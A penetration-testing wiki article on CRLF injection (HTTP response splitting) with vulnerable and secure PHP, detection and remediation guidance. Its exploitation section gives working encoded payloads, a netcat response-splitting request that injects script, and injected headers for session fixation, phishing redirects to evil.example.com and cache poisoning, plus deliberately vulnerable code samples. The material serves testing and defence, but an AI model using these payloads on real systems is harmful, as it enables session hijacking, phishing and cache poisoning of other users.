# CRLF Injection

CRLF injection — also called **HTTP response splitting** — occurs when an application copies user-controlled input into an HTTP response header without stripping carriage return (`\r`, `%0d`) and line feed (`\n`, `%0a`) characters, letting an attacker terminate the current header and dictate what the parser sees next.

> [!warning] Authorized use only
> A successful CRLF injection against a cached or proxied target affects **other users**, not just you. Test only against systems you own or have written authorization to assess, and prefer a local lab for the exploitation steps below.

---

## Overview

HTTP/1.1 is a line-oriented text protocol. `CRLF` (`\r\n`, bytes `0x0D 0x0A`) ends a header line, and a bare `CRLFCRLF` ends the header block and starts the body. The protocol has no other framing — which means that whoever controls a `\r\n` inside a header value controls the structure of the message.

If an application writes user input into a response header unfiltered, an attacker who supplies `%0d%0a` gains the ability to:

- **Append arbitrary headers** — `Set-Cookie`, `Location`, `Access-Control-Allow-Origin`, cache directives.
- **Terminate the header block early** with `%0d%0a%0d%0a` and supply the entire response body.
- **Append a second, complete HTTP response** — the "splitting" in *response splitting*.

### Where the input usually enters

| Sink | Typical parameter | Notes |
| --- | --- | --- |
| `Location` header on a redirect | `?url=`, `?next=`, `?returnTo=` | The single most common CRLF sink; overlaps with [[Open-Redirect-Payload]] |
| `Set-Cookie` value | Language, theme, tracking, or session-affinity cookies | Values are often written raw |
| Custom logging / tracing headers | `X-Request-Id`, `X-Forwarded-*` echoed back | Frequently unvalidated because they are "internal" |
| `Content-Disposition` filename | Download endpoints | Filename is attacker-supplied by definition |
| Reverse-proxy config interpolation | nginx `add_header` / `return 302 $arg_x` | Bypasses the application framework's own protections entirely |

### The four classic consequences

These are the outcomes the technique is worth knowing for, in rough order of severity:

1. **HTTP response splitting.** Injected CRLF characters let the attacker insert additional HTTP headers or fabricate the content of a subsequent response — the foundation for cache poisoning, session fixation, and cross-site scripting.
2. **Cross-site scripting (XSS).** If the injected sequence closes the header block, the attacker controls the response body and can serve script that executes in the target's origin — with no reflection in the application's own HTML required. See [[Cross-Site-Scripting(XSS)]].
3. **Web cache poisoning.** A split response stored by a shared cache is then served to every subsequent visitor of that URL, converting a self-inflicted reflected bug into a stored, persistent attack against all users.
4. **Phishing and deceptive redirects.** Injecting a `Location` header lets the attacker send victims to a credential-harvesting page while the request URL still points at the trusted domain.

> [!note] Relationship to request smuggling
> CRLF injection and [[HTTP-Request-Smuggling]] are the same idea applied at different layers. Smuggling desynchronises the **request** boundary between a front-end and a back-end so an attacker prepends bytes onto someone else's request. CRLF injection desynchronises the **response** boundary so an attacker appends a response of their own. Both end in the same place — a cache or a client attributing attacker bytes to the legitimate origin.

---

## Vulnerable Code

### The illustrative snippet

The example commonly used to introduce this class, `crlf-injection.php`:

```php
<?php

$name = $_GET['name'];

// This code is vulnerable to CRLF injection
$header = "Content-Type: text/html\r\n";
$header .= "Content-Length: " . strlen($name) . "\r\n";

header($header);
echo $name;

?>
```

> [!warning] This snippet does not actually demonstrate CRLF injection — and knowing why matters
> Verified against **PHP 8.4.22** with the built-in server:
>
> - `$name` is only passed to `strlen()`; it is never concatenated into `$header`. There is no CRLF sink here.
> - `header()` is called with a string that already contains two `\r\n` sequences, so PHP rejects it outright on **every** request and logs:
>   `PHP Warning: Header may not contain more than a single header, new line detected in .../crlf-injection.php on line 5`
> - The header is dropped entirely; the response falls back to PHP's default `Content-type: text/html; charset=UTF-8`.
> - `echo $name;` is a genuine **reflected XSS** — `?name=<script>alert(1)</script>` is returned unescaped in the body.
>
> Worse, the snippet produces a classic **false positive**. Request `?name=%0d%0aX-Injected:%20yes` and `curl -i` prints:
>
> ```text
> HTTP/1.1 200 OK
> X-Powered-By: PHP/8.4.22
> Content-type: text/html; charset=UTF-8
>
>
> X-Injected: yes
> ```
>
> `X-Injected: yes` looks like an injected header, but it sits **after the blank line** — it is body text produced by `echo`. Always confirm whether your "injected header" is above or below the header/body separator before reporting.

### A pattern that is genuinely vulnerable

The real sink is user input concatenated into a **single** header value:

```php
<?php
// VULNERABLE: $_GET['url'] is written straight into the Location header.
$url = $_GET['url'];
header("Location: " . $url);
```

On modern PHP this is *blocked*, not exploitable — but the block is a runtime guard, not a fix. Verified on PHP 8.4.22:

```bash
curl -s -i "http://127.0.0.1:8098/redir.php?url=/dashboard"
```

```text
HTTP/1.1 302 Found
X-Powered-By: PHP/8.4.22
Location: /dashboard
Content-type: text/html; charset=UTF-8
```

```bash
curl -s -i "http://127.0.0.1:8098/redir.php?url=%0d%0aX-Injected:%20yes"
```

```text
HTTP/1.1 200 OK
X-Powered-By: PHP/8.4.22
Content-type: text/html; charset=UTF-8
```

The `Location` header is gone, the redirect silently fails, and the error log records `Header may not contain more than a single header, new line detected`. PHP has refused to emit the header since 5.1.2.

> [!tip] Do not conclude "PHP is safe"
> The guard applies to `header()`. It does **not** apply to:
> - Headers written by a reverse proxy from an interpolated variable (nginx `add_header X-Foo $arg_foo;`).
> - Frameworks and languages with weaker or no validation, and older or embedded HTTP stacks.
> - Anything that writes to the socket directly rather than through the runtime's header API.
> - Header *names* or values assembled before being handed to a lower layer.
>
> The vulnerable code is always the same shape: **untrusted bytes reaching a header without CR/LF removal.** Which layer enforces the guard, and whether that layer is present, varies.

---

## Exploitation

### Step 1 — Detect the sink

Send an unambiguous marker header and check whether it lands **above** the blank line:

```bash
curl -s -i --path-as-is "https://target.example.com/redirect?url=%0d%0aX-Crlf-Test:%20confirmed"
```

Encoding variants worth trying when the obvious one is filtered:

```text
%0d%0a          standard CR LF
%0D%0A          uppercase hex
%0a             bare LF (accepted by many lenient parsers)
%0d             bare CR
%23%0d%0a       fragment-prefixed, sometimes skips a URL-decoding filter
%25%30%64%25%30%61   double-encoded %0d%0a, for double-decoding sinks
\r\n            literal bytes, when the value is set from JSON or a header rather than a URL
%E5%98%8D%E5%98%8A   UTF-8 sequences some normalisers fold to CR/LF
```

> [!note] Verify at the byte level
> Use `curl -i | cat -A` or read the raw socket. A rendered response body will happily *display* `X-Crlf-Test: confirmed` as text, and that is not a finding.

### Step 2 — Confirm control of the header block

Verified demonstration against a deliberately vulnerable listener that concatenates the `url` parameter into a `Location` header with no CR/LF filtering.

Benign request:

```bash
printf 'GET /redir?url=%%2Fdashboard HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n' \
  | nc -q2 127.0.0.1 8096 | cat -A
```

```text
HTTP/1.1 302 Found^M$
Location: /dashboard^M$
Content-Length: 0^M$
^M$
```

`cat -A` renders `\r` as `^M` and `\n` as `$`, confirming the framing.

### Step 3 — Split the response

The payload, before URL-encoding — it closes the first response cleanly, then writes a second complete one:

```http
/
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 35

<script>alert(document.domain)</script>
```

Sent as a single URL-encoded parameter value:

```bash
printf 'GET /redir?url=%%2F%%0d%%0aContent-Length:%%200%%0d%%0a%%0d%%0aHTTP%%2f1.1%%20200%%20OK%%0d%%0aContent-Type:%%20text%%2fhtml%%0d%%0aContent-Length:%%2035%%0d%%0a%%0d%%0a%%3Cscript%%3Ealert(document.domain)%%3C%%2fscript%%3E HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n' \
  | nc -q2 127.0.0.1 8096
```

Real output — two responses on one connection:

```text
HTTP/1.1 302 Found
Location: /
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 35

<script>alert(document.domain)</script>
Content-Length: 0
```

Reading the result:

- The first response is the legitimate 302 with a truncated `Location: /`.
- The injected `Content-Length: 0` closes it at zero body bytes.
- The blank line ends the header block; everything after it is parsed as a **new response**.
- The trailing `Content-Length: 0` is the remnant of the original response, now stranded in the injected body. Because the injected `Content-Length: 35` stops the parser before it, the client never sees it — but it is a reliable tell in a packet capture.

### Step 4 — Escalate

| Injected header | Effect |
| --- | --- |
| `Set-Cookie: session=attacker-value; Path=/` | Session fixation — the victim is pinned to a session the attacker knows |
| `Location: https://evil.example.com/login` | Phishing redirect that originates from the trusted domain |
| `Access-Control-Allow-Origin: https://evil.example.com` with `Access-Control-Allow-Credentials: true` | Cross-origin read of authenticated responses |
| `Content-Type: text/html` + a body | Stored XSS in the origin, bypassing every body-level output filter |
| `Cache-Control: public, max-age=31536000` | Forces a shared cache to store the split response |
| `X-XSS-Protection: 0` / removing CSP | Disables client-side defences on the injected response |

### Step 5 — From splitting to cache poisoning

The split response is only *yours* until a shared cache stores it. Escalating requires a cacheable target:

1. Find a URL whose response the CDN or reverse proxy caches — look for `X-Cache`, `Age`, `CF-Cache-Status`, or an `ETag` with `Cache-Control: public`.
2. Check whether the injectable parameter is part of the **cache key**. If it is unkeyed, your payload rides along invisibly and the poisoned entry is served for the clean URL — this is the high-severity case.
3. Send the split payload with a cache-buster first, confirm the poisoning works on a URL nobody else visits, and only then reason about impact.
4. Verify with a **second, clean connection** and no attack parameter. If the clean request returns your injected content, the cache is poisoned.

> [!warning] Stop at the proof
> Poisoning a production cache entry serves your payload to real users until the TTL expires or someone purges it. Demonstrate on a unique cache-buster URL, record the evidence, and report. See [[Web-Cache-Poisoning-via-Ambiguous-Requests]] for the same escalation reached through header ambiguity rather than CRLF.

---

## Impact

| Dimension | Outcome |
| --- | --- |
| Confidentiality | Session theft via injected `Set-Cookie` or permissive CORS headers; body-content disclosure to an attacker origin |
| Integrity | Full control of the response body in the target's origin — arbitrary XSS that bypasses body-level output encoding |
| Availability | Cache poisoning can serve a broken or hostile response for a URL's entire TTL |
| Scope | **All users** once a shared cache stores the split response; without a cache, one victim per delivered link |
| Persistence | Until cache expiry or manual purge — potentially the full `max-age`, often measured in hours or days |
| Bypasses | Body output encoding, CSP delivered on the legitimate response, `HttpOnly` (irrelevant to a fresh injected cookie), same-origin phishing suspicion |
| Chaining | Feeds session fixation, CORS abuse, open redirect, stored XSS, and web cache deception |
| Typical rating | Medium alone; **High to Critical** when the response is cached by a shared proxy or CDN |

Classified as **CWE-113** (Improper Neutralization of CRLF Sequences in HTTP Headers), a child of **CWE-93** (Improper Neutralization of CRLF Sequences).

---

## Remediation

1. **Never place raw user input in a header value.** Where a request-derived value is genuinely needed, map it through a server-side allowlist to a fixed, known-good string rather than passing it through.
2. **Strip or reject CR and LF before the header API is called.** Reject the request outright — silently stripping hides the attack from your logs and can still leave a partially controlled value.
3. **Use the framework's header API and keep it current.** PHP's `header()`, Python's `wsgiref`/`http.client`, Java's `HttpServletResponse`, and Go's `net/http` all validate header values; bypassing them by writing to the socket removes that protection.
4. **Validate redirect targets structurally.** Parse the candidate URL, confirm the scheme is `http`/`https` and the host is on an allowlist, then rebuild the URL from the parsed parts. Do not string-concatenate.
5. **URL-encode values destined for a header**, so a CR or LF can only ever appear as `%0d` / `%0a` literal text.
6. **Validate at the proxy layer too.** nginx, HAProxy, and Apache configurations that interpolate request variables into `add_header` or `return` directives sit *outside* the application's protections; audit them separately.
7. **Reject requests containing raw CR/LF in query strings or headers at the edge**, as a defence-in-depth WAF rule — never as the primary control.
8. **Set restrictive cache keys.** If every input that can influence the response is part of the cache key, an injection can only ever poison the attacker's own cache entry.
9. **Ship a strict `Content-Security-Policy`** so an injected body cannot load or execute external script; see [[Analyse-HTTP-Response-Security-Headers]].

---

## Secure Example

The vulnerable redirect, rewritten so the header value can never carry attacker-controlled framing:

```php
<?php
declare(strict_types=1);

/**
 * Only these destinations are ever emitted in a Location header.
 * The user supplies a key, not a URL.
 */
const REDIRECT_TARGETS = [
    'dashboard' => '/dashboard',
    'profile'   => '/account/profile',
    'billing'   => '/account/billing',
];

$key = (string) ($_GET['to'] ?? '');

if (!array_key_exists($key, REDIRECT_TARGETS)) {
    http_response_code(400);
    exit('Unknown redirect target');
}

header('Location: ' . REDIRECT_TARGETS[$key], true, 302);
exit;
```

If an arbitrary path really must be accepted, validate it structurally and reject anything containing control characters:

```php
<?php
function safe_relative_path(string $candidate): ?string
{
    // Reject any C0 control character, DEL, or raw CR/LF outright.
    if (preg_match('/[\x00-\x1F\x7F]/', $candidate) === 1) {
        return null;
    }

    $parts = parse_url($candidate);
    if ($parts === false) {
        return null;
    }

    // Relative paths only: no scheme, no host, no userinfo.
    if (isset($parts['scheme'], $parts['host'], $parts['user'])) {
        return null;
    }

    $path = $parts['path'] ?? '/';
    if ($path === '' || $path[0] !== '/' || str_starts_with($path, '//')) {
        return null;
    }

    // Rebuild from parsed components rather than reusing the input string.
    $rebuilt = $path;
    if (isset($parts['query'])) {
        $rebuilt .= '?' . $parts['query'];
    }

    return $rebuilt;
}

$target = safe_relative_path((string) ($_GET['url'] ?? ''));

if ($target === null) {
    http_response_code(400);
    exit('Invalid redirect target');
}

header('Location: ' . $target, true, 302);
exit;
```

And at the proxy layer, where the framework's guard does not reach:

```nginx
# UNSAFE — $arg_next is interpolated into a header with no validation.
# add_header X-Next $arg_next;

# Safe: reject any request whose query string contains a raw or encoded CR/LF
# before it can reach an interpolating directive.
location / {
    if ($query_string ~* "(%0d|%0a|\r|\n)") {
        return 400;
    }
    proxy_pass http://app_upstream;
}
```

---

## Detection & Blue-Team

### At the application

- **Alert on the runtime's own rejection.** PHP logs `Header may not contain more than a single header, new line detected`. Equivalent guards exist in other stacks. In production this warning is almost never benign — it means untrusted bytes reached a header API, so route it to the SIEM rather than the error log.
- **Log the sink, not just the request.** Record the final value of every dynamically built header alongside the request id, so an injection is provable after the fact.
- **Grep the codebase for the pattern**, then review each hit for whether the interpolated value can be request-derived:

```bash
grep -rn --include='*.php' -E 'header\s*\(\s*["'"'"'][^"'"'"']*["'"'"']\s*\.' .
grep -rn --include='*.py'  -E 'Response\(.*headers\s*=' .
grep -rn --include='*.conf' -E 'add_header[^;]*\$(arg_|http_|request_)' .
```

### At the edge

- **Alert on raw or encoded CR/LF in any request component** — `%0d`, `%0a`, `%0D`, `%0A`, the double-encoded `%250d%250a`, and the `%E5%98%8D%E5%98%8A` overlong forms. Legitimate traffic does not contain these in a query string.
- **Alert on `HTTP/1.` appearing inside a parameter value.** A split payload has to fabricate a status line, and that string in a query parameter is close to a zero-false-positive signal.
- **Watch for a rise in responses whose `Content-Length` disagrees with the bytes actually written**, or connections carrying more responses than requests — that ratio is the wire-level signature of splitting.

### In the cache

- **Baseline your cache keys and alert on drift.** An unkeyed input is the difference between a self-inflicted bug and a site-wide compromise.
- **Monitor for cached entries whose body does not match the origin's** — periodic origin-versus-edge comparison for high-traffic URLs catches poisoning that no request-side rule saw.
- **Have a purge runbook ready.** Detection is worthless if evicting a poisoned entry takes an hour of coordination.

### False positives to rule out first

| Observation | Likely explanation |
| --- | --- |
| Marker appears **after** the blank line | Reflected in the body, not injected as a header — this is XSS, not CRLF injection |
| Marker appears in the body of an error page | The framework rejected the header and rendered the value as text |
| Header present in `curl` output but absent in a raw socket capture | A local proxy or `curl` normalisation artefact, not the origin's response |
| Injection works only over HTTP/2 | HTTP/2 uses binary framing with length-prefixed fields; CR/LF has no framing meaning there, so a true HTTP/2 split is not possible — check whether a downgrade to HTTP/1.1 is occurring at the edge |

---

## References

- CWE-113 — Improper Neutralization of CRLF Sequences in HTTP Headers: [https://cwe.mitre.org/data/definitions/113.html](https://cwe.mitre.org/data/definitions/113.html)
- CWE-93 — Improper Neutralization of CRLF Sequences: [https://cwe.mitre.org/data/definitions/93.html](https://cwe.mitre.org/data/definitions/93.html)
- OWASP — HTTP Response Splitting: [https://owasp.org/www-community/attacks/HTTP_Response_Splitting](https://owasp.org/www-community/attacks/HTTP_Response_Splitting)
- RFC 9110 §5.5 — Field values, and why CR/LF are forbidden in them: [https://www.rfc-editor.org/rfc/rfc9110.html#name-field-values](https://www.rfc-editor.org/rfc/rfc9110.html#name-field-values)
- RFC 9112 — HTTP/1.1 message syntax and framing: [https://www.rfc-editor.org/rfc/rfc9112.html](https://www.rfc-editor.org/rfc/rfc9112.html)
- PHP manual — `header()` and its CR/LF restriction: [https://www.php.net/manual/en/function.header.php](https://www.php.net/manual/en/function.header.php)
- PortSwigger — Web cache poisoning: [https://portswigger.net/web-security/web-cache-poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- PortSwigger — HTTP request smuggling: [https://portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling)

---

## Related
- [[HTTP-Request-Smuggling]] — the same framing-ambiguity idea applied to requests rather than responses.
- [[Web-Cache-Poisoning-via-Ambiguous-Requests]] — the escalation path that turns a split response into a stored, shared attack.
- [[HTTP-Host-Header-Attacks]] — a sibling class of header-trust bugs with the same root cause.
- Header-Injections — the broader header-injection family and its testing methodology.
- HTTP-Header-Injection — defensive treatment of the same bug from the PHP-development side.
- [[Open-Redirect-Payload]] — the `Location` sink is shared; redirect payloads and CRLF payloads test the same parameters.
- [[Cross-Site-Scripting(XSS)]] — what a controlled response body becomes once the header block is closed.
- [[Generic-XSS-Payloads]] — bodies worth injecting once splitting is confirmed.
- [[Analyse-HTTP-Response-Security-Headers]] — reading response headers carefully, which is how these injections are spotted.
- [[Code-Injection]] — the wider injection class this belongs to.
- [[Web-Application-Penetration-Test]] — parent testing hub.
